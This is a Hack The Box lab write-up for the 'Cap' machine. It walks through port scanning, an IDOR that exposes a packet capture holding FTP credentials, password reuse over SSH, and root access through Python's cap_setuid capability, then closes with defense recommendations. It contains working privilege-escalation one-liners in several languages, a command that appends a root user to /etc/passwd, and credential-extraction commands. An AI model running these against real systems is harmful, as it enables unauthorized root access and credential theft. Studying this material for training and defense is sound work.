# Cap — Hack The Box (Starting Point)

**OS:** Linux  
**Difficulty:** Very Easy  
**IP:** 10.129.250.138  
**Creator:** InfoSecJack  
**Release Date:** 2021  

---

## Summary

Cap is a very easy Linux machine from the HTB Starting Point track that introduces three foundational penetration testing concepts: **IDOR (Insecure Direct Object Reference)**, **PCAP analysis**, and **Linux Capabilities privilege escalation**. The target runs a Python-based web dashboard (Gunicorn WSGI server) that provides network monitoring features, including downloadable PCAP captures. The key vulnerability is an IDOR flaw in the capture download endpoint — by manipulating the numeric ID in the URL from `/data/1` to `/data/0`, an attacker can access another user's packet capture containing plaintext FTP credentials. These credentials are reused for SSH, granting user-level access. Privilege escalation exploits a misconfigured Linux Capability — Python 3.8 has the `cap_setuid` capability, allowing any user running Python to change their effective UID to root (UID 0).

Despite being rated "Very Easy," this machine teaches techniques that appear frequently in real-world assessments: IDOR is consistently in the OWASP Top 10, PCAP credential extraction is a standard forensics task, and Linux Capabilities are a lesser-known but powerful privilege escalation vector that many administrators overlook.

**Estimated completion time:** 15–30 minutes

---

## Attack Chain

```
Nmap Scan
 ├── Port 21 — FTP (vsftpd 3.0.3) → anonymous login allowed → no useful files
 ├── Port 22 — SSH (OpenSSH 8.2p1) → requires credentials
 └── Port 80 — HTTP (Gunicorn) → network monitoring dashboard
      └── IDOR: /data/1 → /data/0 → download PCAP with FTP credentials
           └── PCAP Analysis (Wireshark) → nathan:Buck3tH4TF0RM3!
                └── Password reuse → SSH as nathan → user.txt
                     └── getcap → python3.8 has cap_setuid
                          └── os.setuid(0) → root shell → root.txt
```

---

## Enumeration

### Initial Port Scan

```bash
nmap -sC -sV -Pn 10.129.250.138
```

The `-sC` flag runs default NSE scripts, `-sV` probes for service versions, and `-Pn` skips host discovery (useful for HTB machines that may not respond to ICMP).

Expected output:
```
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.3
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_drwxr-xr-x    2 1001     1001         4096 May 23  2021 ...
| ftp-syst:
|   STAT:
|_  FTP server status: Connected to ::ffff:10.10.14.X
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 fa:80:a9:b2:ca:3b:88:69:a4:28:9e:39:0a:f9:aa:67 (RSA)
|   256 96:d8:f8:e3:e8:f7:71:36:c5:49:d5:9d:b6:a4:c9:0c (ECDSA)
|_  256 3f:d0:ff:91:eb:3b:f6:e1:9f:2e:8d:de:b3:de:b2:18 (ED25519)
80/tcp open  http    gunicorn
|_http-title: Security Dashboard
|_http-server-header: gunicorn
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel
```

| Port | Service | Version | Notes |
|------|---------|---------|-------|
| 21 | FTP | vsftpd 3.0.3 | Anonymous login allowed |
| 22 | SSH | OpenSSH 8.2p1 | Standard SSH, needs credentials |
| 80 | HTTP | Gunicorn (Python WSGI) | Security Dashboard web app |

### Understanding the Services

**vsftpd 3.0.3 (Very Secure FTP Daemon):**
vsftpd is one of the most common FTP servers on Linux. Version 3.0.3 has no known critical vulnerabilities (unlike the infamous vsftpd 2.3.4 which had a backdoor). The nmap output shows anonymous login is allowed — this is a common misconfiguration.

**Gunicorn (Green Unicorn):**
Gunicorn is a Python WSGI (Web Server Gateway Interface) HTTP server. Its presence tells us the web application is written in Python (likely Flask or Django). This is useful for later exploitation as we know we can target Python-specific vulnerabilities.

### Full Port Scan

For completeness, always run a full port scan to find non-standard ports:

```bash
nmap -p- -sV --min-rate 5000 10.129.250.138
```

No additional ports are found in this case.

### UDP Scan (Optional)

```bash
nmap -sU --top-ports 100 --min-rate 5000 10.129.250.138
```

UDP scanning is slower but can reveal services like SNMP (161), TFTP (69), or DNS (53) that TCP scans miss.

---

## FTP Enumeration — Deep Dive

### What is FTP?

FTP (File Transfer Protocol) is one of the oldest network protocols, defined in RFC 959 (1985). It operates on two channels:

| Channel | Port | Purpose |
|---------|------|---------|
| **Control** | 21 | Commands and responses (USER, PASS, LIST, RETR, etc.) |
| **Data** | 20 (active) or random (passive) | Actual file transfers |

**Critical security issue:** FTP transmits everything in **plaintext** — including usernames, passwords, and file contents. Anyone performing a man-in-the-middle attack or capturing network traffic can read FTP credentials.

### Active vs Passive Mode

| Mode | How it works | Firewall implications |
|------|-------------|----------------------|
| **Active** | Server connects back to client on port 20 | Often blocked by client firewalls |
| **Passive** | Client connects to server on a random high port | Works through most firewalls |

Modern FTP clients default to passive mode. When connecting with `ftp`, use `passive` command to toggle.

### Anonymous FTP Login

```bash
ftp 10.129.250.138
# Username: anonymous
# Password: (blank — press Enter, or use any email address)
```

Anonymous FTP allows anyone to connect without real credentials. It is meant for public file repositories but is often enabled by mistake on internal servers.

**Common FTP Enumeration Commands:**
```bash
ftp> ls -la            # List all files including hidden
ftp> pwd               # Print current directory
ftp> cd ..             # Navigate up
ftp> binary            # Switch to binary transfer mode (important for non-text files)
ftp> get <file>        # Download a file
ftp> mget *            # Download all files
ftp> put <file>        # Upload a file (if writable)
```

**On this machine:** Anonymous FTP is accessible but contains no immediately useful files. The real attack path is through the web application.

### FTP Security Alternatives

| Protocol | Port | Security |
|----------|------|----------|
| FTP | 21 | None — plaintext |
| FTPS | 990 | TLS encryption on control channel |
| SFTP | 22 | SSH-based, fully encrypted |
| SCP | 22 | SSH-based, encrypted file copy |

Always recommend SFTP or SCP over FTP in assessments.

---

## Web Application Enumeration

### Initial Browsing

Navigating to `http://10.129.250.138` reveals a **Security Dashboard** — a network monitoring application. The dashboard shows:
- Network statistics
- Recent connection logs
- A feature to download PCAP captures

The URL structure for downloads:
```
http://10.129.250.138/data/1
http://10.129.250.138/data/2
http://10.129.250.138/data/3
```

Each number corresponds to a capture session ID. The application does not validate whether the requesting user owns the capture — this is the IDOR vulnerability.

### Directory Enumeration (Optional)

```bash
gobuster dir -u http://10.129.250.138 -w /usr/share/wordlists/dirb/common.txt
```

Or with ffuf:
```bash
ffuf -u http://10.129.250.138/FUZZ -w /usr/share/wordlists/dirb/common.txt
```

This may reveal additional endpoints, but the main attack vector is already visible in the navigation.

---

## Exploitation — IDOR (Insecure Direct Object Reference)

### What is IDOR?

IDOR (Insecure Direct Object Reference) is a type of **Broken Access Control** vulnerability (OWASP A01:2021). It occurs when an application exposes a direct reference to an internal object (a database record, file, or resource) and fails to verify that the requesting user is authorized to access it.

### IDOR Classification

| Type | Description | Example |
|------|-------------|---------|
| **Direct Object Reference** | Sequential or predictable IDs in URLs | `/api/user/1001` → `/api/user/1002` |
| **Indirect Object Reference** | Mapping through another identifier | `/download?file=report_q3.pdf` → `report_q1.pdf` |
| **Path Traversal IDOR** | File path manipulation | `/files/users/john/doc.pdf` → `/files/users/admin/doc.pdf` |
| **Parameter Manipulation** | Changing request parameters | `POST: account_id=1001` → `account_id=1002` |

### OWASP Classification

IDOR falls under **OWASP A01:2021 — Broken Access Control**, which moved from #5 to #1 in the 2021 Top 10. This category covers any failure to enforce authorization checks, including:
- Missing function-level access control
- Insecure direct object references
- CORS misconfiguration
- Directory traversal

### Real-World IDOR Examples

| Incident | Impact |
|----------|--------|
| **Parler Data Breach (2021)** | Sequential post IDs allowed scraping of 70TB of user data including GPS coordinates and deleted posts |
| **Facebook (2019)** | Phone number lookups via sequential user IDs exposed millions of records |
| **First American Financial (2019)** | Sequential document IDs exposed 885 million financial records including bank account numbers and SSNs |
| **AT&T iPad (2010)** | Sequential ICC-ID numbers exposed email addresses of 114,000 iPad owners |

### Discovering the Vulnerability on Cap

The URL `/data/1` shows capture session 1. Testing with `/data/0`:

```
http://10.129.250.138/data/0
```

This returns a different capture session — session 0 — which belongs to another user and contains sensitive data. The application never checks if the current user should have access to this session.

**Testing methodology for IDOR:**
1. Identify resource identifiers in URLs, POST bodies, cookies, or headers
2. Test boundary values: 0, 1, -1, 999999
3. Test with IDs of other known resources
4. Test with UUIDs if applicable (try sequential or timestamp-based)
5. Check if authorization is enforced server-side vs only client-side

### Downloading the PCAP

Download the PCAP file from `/data/0` (there is a download button on the page, or save the .pcap file directly).

---

## PCAP Analysis — Extracting Credentials

### What is a PCAP?

PCAP (Packet CAPture) files store raw network traffic captured by tools like Wireshark, tcpdump, or tshark. They contain the full contents of every packet that crossed the network interface during the capture, including:
- Source and destination IP addresses
- Protocol information
- **Full payload data** (including credentials in plaintext protocols)

### Opening the PCAP in Wireshark

```bash
wireshark 0.pcap
```

Or from command line with tshark:
```bash
tshark -r 0.pcap -Y ftp
```

### Protocols That Leak Credentials in PCAP

| Protocol | Port | What leaks | Wireshark filter |
|----------|------|-----------|-----------------|
| **FTP** | 21 | USER and PASS commands in cleartext | `ftp` |
| **Telnet** | 23 | Everything including passwords | `telnet` |
| **HTTP Basic Auth** | 80 | Base64-encoded credentials (easily decoded) | `http.authorization` |
| **SMTP** | 25 | AUTH PLAIN/LOGIN credentials (Base64) | `smtp` |
| **POP3** | 110 | USER and PASS commands in cleartext | `pop` |
| **IMAP** | 143 | LOGIN credentials in cleartext | `imap` |
| **LDAP** | 389 | Simple bind credentials in cleartext | `ldap` |
| **MySQL** | 3306 | Login credentials in some auth modes | `mysql` |
| **SNMP** | 161 | Community strings (effectively passwords) | `snmp` |

### Filtering for FTP Credentials

Apply the Wireshark display filter:
```
ftp
```

The capture reveals a plaintext FTP login session:
```
Request: USER nathan
Response: 331 Please specify the password.
Request: PASS Buck3tH4TF0RM3!
Response: 230 Login successful.
```

**Extracted credentials:**
- **Username:** `nathan`
- **Password:** `Buck3tH4TF0RM3!`

### Alternative PCAP Analysis Tools

| Tool | Use case |
|------|----------|
| **Wireshark** | GUI-based, best for interactive analysis |
| **tshark** | Command-line Wireshark — scriptable |
| **tcpdump** | Lightweight capture and basic analysis |
| **NetworkMiner** | Automatic credential extraction, file carving |
| **PCredz** | Automatic credential extraction from PCAPs |
| **Chaosreader** | Automatic session reconstruction |

```bash
# Extract FTP credentials with tshark
tshark -r 0.pcap -Y "ftp.request.command == USER || ftp.request.command == PASS" -T fields -e ftp.request.arg

# Extract HTTP credentials
tshark -r 0.pcap -Y "http.authorization" -T fields -e http.authorization
```

---

## User Flag — SSH Access

### Password Reuse

Credentials found in one service often work on other services — this is called **password reuse** or **credential stuffing**. Always test discovered credentials against all available services:

```bash
# Try FTP credentials on SSH
ssh nathan@10.129.250.138
# Password: Buck3tH4TF0RM3!
```

Login succeeds. The FTP password is reused for the SSH account.

### Shell Stabilization

After logging in via SSH, the shell is already stable (interactive PTY). However, for reference — when receiving a reverse shell from an exploit, stabilization is essential:

```bash
# Step 1: Spawn a PTY (pseudo-terminal)
python3 -c 'import pty; pty.spawn("/bin/bash")'

# Step 2: Background the shell
Ctrl+Z

# Step 3: Configure terminal on attacker machine
stty raw -echo; fg

# Step 4: Set terminal type (enables clear, tab completion, arrow keys)
export TERM=xterm
```

### Post-Exploitation Enumeration

After gaining a user shell, perform standard enumeration:

```bash
# Identity
whoami                  # nathan
id                      # uid=1001(nathan) gid=1001(nathan) groups=1001(nathan)
hostname                # cap

# System info
uname -a                # Linux cap 5.4.0-80-generic #90-Ubuntu SMP x86_64
cat /etc/os-release     # Ubuntu 20.04.2 LTS

# Network
ip addr                 # 10.129.250.138 (eth0)
ss -tlnp                # Listening ports

# Users
cat /etc/passwd | grep -v nologin | grep -v false
# root:x:0:0:root:/root:/bin/bash
# nathan:x:1001:1001::/home/nathan:/bin/bash

# Sudo check
sudo -l                 # May not have sudo privileges

# SUID binaries
find / -perm -4000 -type f 2>/dev/null

# Linux Capabilities (KEY!)
getcap -r / 2>/dev/null

# Cron jobs
crontab -l
cat /etc/crontab
ls -la /etc/cron.*

# Writable directories
find / -writable -type d 2>/dev/null

# History files
cat ~/.bash_history
cat ~/.python_history
```

### User Flag

```bash
cat /home/nathan/user.txt
```

---

## Privilege Escalation — Linux Capabilities

### What Are Linux Capabilities?

The traditional Unix security model is binary: processes run as either **root** (UID 0, all privileges) or as a regular user (limited privileges). This creates a problem — many programs need just one specific root privilege (like binding to port 80), but SUID gives them ALL root privileges.

**Linux Capabilities** (introduced in kernel 2.2) solve this by splitting root's powers into ~40 individual capabilities that can be assigned independently to executables.

### How Capabilities Differ from SUID

| Feature | SUID | Capabilities |
|---------|------|-------------|
| Privilege scope | ALL root privileges | Specific, granular privileges |
| Risk | Complete system compromise | Limited to the granted capability |
| Discovery | `find / -perm -4000` | `getcap -r /` |
| Common | Very common, well-known | Less common, often overlooked |
| Exploitation DB | GTFOBins (SUID section) | GTFOBins (Capabilities section) |

### Capability Sets

Each capability can be in three sets:

| Set | Abbreviation | Meaning |
|-----|-------------|---------|
| **Effective** | `e` | The capability is active right now |
| **Permitted** | `p` | The capability can be activated |
| **Inheritable** | `i` | The capability survives an exec() |

The notation `+eip` means the capability is in all three sets (effective + inheritable + permitted).

### Dangerous Linux Capabilities

| Capability | Risk Level | What it allows | Exploitation |
|-----------|------------|----------------|-------------|
| **cap_setuid** | **CRITICAL** | Change process UID | `os.setuid(0)` → root |
| **cap_setgid** | **CRITICAL** | Change process GID | `os.setgid(0)` → root group |
| **cap_dac_override** | **HIGH** | Bypass ALL file read/write/execute permission checks | Read /etc/shadow, write /etc/passwd |
| **cap_dac_read_search** | **HIGH** | Bypass file read and directory search permissions | Read /etc/shadow, any file |
| **cap_sys_admin** | **CRITICAL** | Mount filesystems, BPF, namespace manipulation | Mount host FS in container → root |
| **cap_sys_ptrace** | **HIGH** | Trace and modify other processes | Inject shellcode into root processes |
| **cap_fowner** | **HIGH** | Bypass file ownership checks | Modify any file's permissions |
| **cap_chown** | **HIGH** | Change file ownership | Take ownership of /etc/shadow |
| **cap_net_bind_service** | **LOW** | Bind to privileged ports (< 1024) | Generally not exploitable for privesc |
| **cap_net_raw** | **MEDIUM** | Use raw sockets | Network sniffing, crafted packets |
| **cap_sys_module** | **CRITICAL** | Load/unload kernel modules | Load malicious kernel module → root |

### Discovery on This Machine

```bash
getcap -r / 2>/dev/null
```

Output:
```
/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
```

**Analysis:**
- `/usr/bin/python3.8` has **cap_setuid** — this is an instant root path
- **cap_net_bind_service** — allows binding to ports below 1024, not useful for privesc
- **+eip** — the capability is in all three sets (effective, inheritable, permitted)

### Why cap_setuid on Python is Dangerous

When Python has `cap_setuid`:
1. Any user can run `/usr/bin/python3.8`
2. Python can call `os.setuid(0)` to change its effective UID to root
3. Python then spawns a child process (shell) that inherits the root UID
4. The attacker now has a root shell

This is functionally equivalent to having a SUID root Python binary, but is often overlooked because administrators don't realize capabilities grant the same power.

### Exploitation

```bash
/usr/bin/python3.8 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

**Breakdown of the one-liner:**
1. `import os` — import the OS module for system calls
2. `os.setuid(0)` — set the effective user ID to 0 (root). This succeeds because of `cap_setuid`
3. `os.system("/bin/bash")` — spawn a Bash shell. Since the UID is now 0, this is a root shell

**Alternative Python privesc commands:**
```bash
# Spawn interactive root shell
/usr/bin/python3.8 -c 'import os; os.setuid(0); os.execvp("/bin/bash", ["/bin/bash", "-p"])'

# Read root flag directly
/usr/bin/python3.8 -c 'import os; os.setuid(0); print(open("/root/root.txt").read())'

# Add a new root user to /etc/passwd
/usr/bin/python3.8 -c 'import os; os.setuid(0); f=open("/etc/passwd","a"); f.write("hacker:$1$xyz$hash:0:0:root:/root:/bin/bash\n"); f.close()'
```

### Exploitation with Other Interpreters

If other interpreters had cap_setuid:

```bash
# Perl
/usr/bin/perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/bash";'

# Ruby
/usr/bin/ruby -e 'Process::Sys.setuid(0); exec "/bin/bash"'

# Node.js
/usr/bin/node -e 'process.setuid(0); require("child_process").spawn("/bin/bash", {stdio: "inherit"})'
```

### Root Flag

```bash
whoami
# root

cat /root/root.txt
```

---

## Flags

| Flag | Location | Method |
|------|----------|--------|
| user.txt | `/home/nathan/user.txt` | IDOR → PCAP credentials → SSH as nathan |
| root.txt | `/root/root.txt` | Linux Capabilities: python3.8 cap_setuid → root shell |

---

## Tools Used

| Tool | Purpose | Installation |
|------|---------|-------------|
| nmap | Port scanning and service detection | Pre-installed on Kali |
| ftp | FTP client for anonymous access | Pre-installed on most Linux |
| Wireshark | PCAP analysis and credential extraction | `apt install wireshark` |
| tshark | Command-line PCAP analysis | Included with Wireshark |
| ssh | Secure Shell remote access | Pre-installed |
| gobuster | Web directory enumeration | `apt install gobuster` |
| getcap | List Linux capabilities on files | Pre-installed (libcap2-bin) |
| python3 | Used for privilege escalation | Pre-installed on target |

---

## Alternative Approaches

### Alternative IDOR Discovery
- **Burp Suite Intruder** — Automate ID enumeration: set the ID as a payload position and iterate through 0–100
- **ffuf** — `ffuf -u http://10.129.250.138/data/FUZZ -w <(seq 0 100)` to fuzz the ID parameter
- **Manual testing** — Start from 0 and increment, checking for different response sizes

### Alternative Credential Sources
If the PCAP did not contain FTP credentials, other approaches:
- Check for HTTP Basic Auth in the PCAP (`http.authorization` filter)
- Look for Telnet sessions (`telnet` filter)
- Extract SMTP credentials (`smtp.auth` filter)
- Use NetworkMiner for automatic credential extraction

### Alternative Privilege Escalation Paths
Even without the Python capability, an attacker should check:
- `sudo -l` — check sudo permissions
- SUID binaries — `find / -perm -4000 -type f 2>/dev/null`
- Writable cron jobs
- Kernel exploits (kernel 5.4.0-80 may have CVEs)
- Writable /etc/passwd (add a root-equivalent user)
- SSH key access to root
- Internal services running as root

---

## Defense Recommendations

### Preventing IDOR
1. **Implement server-side authorization checks** — verify the requesting user owns the resource
2. **Use non-sequential, random identifiers** — UUIDs instead of auto-incrementing integers
3. **Implement object-level access control** — check permissions for every request, not just at login
4. **Log and monitor access patterns** — alert on users accessing many different resource IDs rapidly
5. **Rate limiting** — prevent automated enumeration of IDs

### Preventing FTP Credential Theft
1. **Replace FTP with SFTP or SCP** — encrypted alternatives
2. **Disable anonymous FTP** — unless specifically needed for a public file server
3. **Network segmentation** — limit who can capture traffic
4. **Monitor for plaintext protocols** — IDS/IPS rules for unencrypted credentials on the wire

### Preventing Capability Abuse
1. **Audit capabilities regularly** — `getcap -r / 2>/dev/null` should be part of hardening
2. **Never set cap_setuid on interpreters** — Python, Perl, Ruby, Node.js
3. **Use the principle of least privilege** — only grant the specific capability needed
4. **Monitor capability changes** — auditd rules for `setcap` commands
5. **Remove unnecessary capabilities** — `setcap -r /path/to/binary` removes all capabilities

### Preventing Password Reuse
1. **Different passwords for different services** — use a password manager
2. **Implement MFA** — multi-factor authentication on SSH and other services
3. **Regular credential rotation** — automated password changes
4. **Credential monitoring** — detect when known credentials are used on unexpected services

---

## Key Takeaways

1. **IDOR is OWASP #1** — Broken Access Control (which includes IDOR) is the most common web vulnerability category. Always test for IDOR by manipulating resource identifiers in URLs, POST parameters, cookies, and headers. Even "Very Easy" machines can teach the concept that caused some of the largest data breaches in history

2. **FTP is Inherently Insecure** — FTP transmits credentials in plaintext. Any PCAP capture of FTP traffic immediately reveals usernames and passwords. In 2024+, there is no valid reason to use unencrypted FTP in a production environment. Always recommend SFTP/SCP in assessment reports

3. **PCAP Analysis is a Core Skill** — Understanding how to analyze network captures is essential for both offensive and defensive security. Tools like Wireshark and tshark are used in forensics, incident response, and penetration testing. Know the Wireshark filters for common credential-leaking protocols

4. **Password Reuse is Universal** — When you find credentials for one service, always test them on every other available service. In real environments, password reuse between FTP, SSH, email, and web applications is extremely common. This is why credential stuffing attacks are so effective

5. **Linux Capabilities are Overlooked** — `getcap -r / 2>/dev/null` is an essential privilege escalation check that many testers forget. While SUID is well-known, capabilities achieve the same result more quietly. `cap_setuid` on any interpreter (Python, Perl, Ruby) is an instant root path. Always check GTFOBins for exploitation methods

6. **Enumeration Before Exploitation** — Even on a "Very Easy" machine, the attack follows a methodical enumeration process: scan → identify services → enumerate each service → discover vulnerabilities → exploit. This methodology scales directly to harder machines and real-world engagements

7. **OSCP Relevance** — IDOR, PCAP analysis, and Linux Capabilities all appear in OSCP. The cap_setuid privilege escalation pattern specifically is a common OSCP exam vector. The enumeration methodology (nmap → web → privesc) is the foundation of every OSCP machine

---

## References

- OWASP Testing Guide — IDOR: https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/05-Authorization_Testing/04-Testing_for_Insecure_Direct_Object_References
- Linux Capabilities Manual: `man 7 capabilities`
- GTFOBins — Python Capabilities: https://gtfobins.github.io/gtfobins/python/#capabilities
- Wireshark Display Filter Reference: https://www.wireshark.org/docs/dfref/
- HackTricks — Linux Capabilities: https://book.hacktricks.xyz/linux-hardening/privilege-escalation/linux-capabilities
- vsftpd Configuration Guide: `man vsftpd.conf`
- CWE-639 — Authorization Bypass Through User-Controlled Key: https://cwe.mitre.org/data/definitions/639.html
